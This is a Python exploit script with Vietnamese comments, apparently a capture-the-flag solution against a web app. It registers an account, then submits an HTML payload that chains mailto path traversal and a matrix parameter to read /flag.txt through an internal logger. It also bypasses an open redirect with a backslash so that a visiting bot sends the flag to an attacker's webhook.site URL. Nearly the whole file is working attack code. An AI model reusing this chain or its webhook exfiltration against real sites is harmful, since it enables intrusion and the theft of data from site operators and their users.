import requests
import time

TARGET_URL = "http://localhost:5000" # Thay bằng URL server thật
# Thay bằng host Webhook của bạn (Chỉ lấy phần domain, không có http://)
MY_WEBHOOK = "webhook.site/f0ccd9c7-5dc2-46de-adf8-57d18593925d" 

def exploit():
    s = requests.Session()
    username = "hacker_revenge_final"
    password = "123"

    print("[*] 1. Đăng ký & Đăng nhập...")
    s.post(f"{TARGET_URL}/register", data={"username": username, "password": password})
    s.post(f"{TARGET_URL}/login", data={"username": username, "password": password})

    # Payload Full Chain:
    # - log-link: mailto + path traversal + Matrix param (;) để đọc flag nội bộ
    # - user-id: lùi thư mục gọi /logout + Bypass Open Redirect bằng dấu \
    payload_comment = (
        '<a id="log-link" href="mailto:a/../../logger/read?a=1;file=/flag.txt"></a>'
        f'<span id="user-id">../../../../logout?redirect=http://{MY_WEBHOOK}\\localhost</span>'
    )

    print("[*] 2. Gửi Payload khai thác...")
    s.post(f"{TARGET_URL}/evaluate", data={
        "url": f"{TARGET_URL}/",
        "comment": payload_comment
    })

    print("[*] 3. Thành công! Đang chờ Bot gửi cờ về Webhook...")
    print("[*] Hãy kiểm tra Webhook của bạn. Flag sẽ nằm trong tham số ?data=")

if __name__ == "__main__":
    exploit()